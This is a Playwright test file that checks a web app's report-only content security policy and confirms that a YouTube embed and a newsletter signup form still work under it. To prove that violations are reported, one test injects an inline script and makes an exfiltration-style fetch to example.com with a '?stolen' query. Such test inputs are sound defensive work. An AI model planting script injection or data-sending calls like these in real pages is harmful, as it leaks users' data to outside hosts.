import { test, expect, moreTile, openApp, tab } from './app.js'

// Every other test also fails when the app does something the policy in csp.js does not allow.

test('the content security policy is sent, and code from elsewhere is reported', async ({ page, policyReports }) => {
  const response = await page.goto('/')
  const policy = response.headers()['content-security-policy-report-only']
  expect(policy).toContain("default-src 'self'")
  expect(policy.match(/script-src [^;]*/)[0]).not.toContain('unsafe')

  await page.evaluate(() => {
    const code = document.createElement('script')
    code.textContent = 'window.injected = true'
    document.head.append(code)
    fetch('https://example.com/?stolen').catch(() => {})
  })
  // The browser can report the same thing twice.
  await expect
    .poll(() => [...new Set(policyReports)].sort())
    .toEqual(['connect-src: https://example.com/?stolen on /', 'script-src-elem: inline on /'])
  await page.goto('about:blank') // No more reports can come.
  policyReports.length = 0 // These were expected, so they must not fail the test.
})

test('the policy allows a YouTube video', async ({ page, external }) => {
  await openApp(page, '/tools/a-b-c-d-e')
  await page.getByRole('button', { name: 'Videos' }).click()
  await page.locator('#videos .lty-playbtn').first().click()
  await expect.poll(() => external.some((url) => url.startsWith('https://i.ytimg.com/'))).toBe(true)
  await expect.poll(() => external.some((url) => url.startsWith('https://www.youtube-nocookie.com/embed/'))).toBe(true)
})

test('the policy allows signing up for the newsletter', async ({ page, external }) => {
  await openApp(page)
  await tab(page, 'More').click()
  await moreTile(page, 'Newsletter').click()
  await page.getByPlaceholder('Email address').fill('someone@example.com')
  await page.locator('#OPT_IN').check()
  await page.locator('#sib-form button[type="submit"]').click()
  await expect.poll(() => external.some((url) => url.startsWith('https://d44b221a.sibforms.com/'))).toBe(true)
})
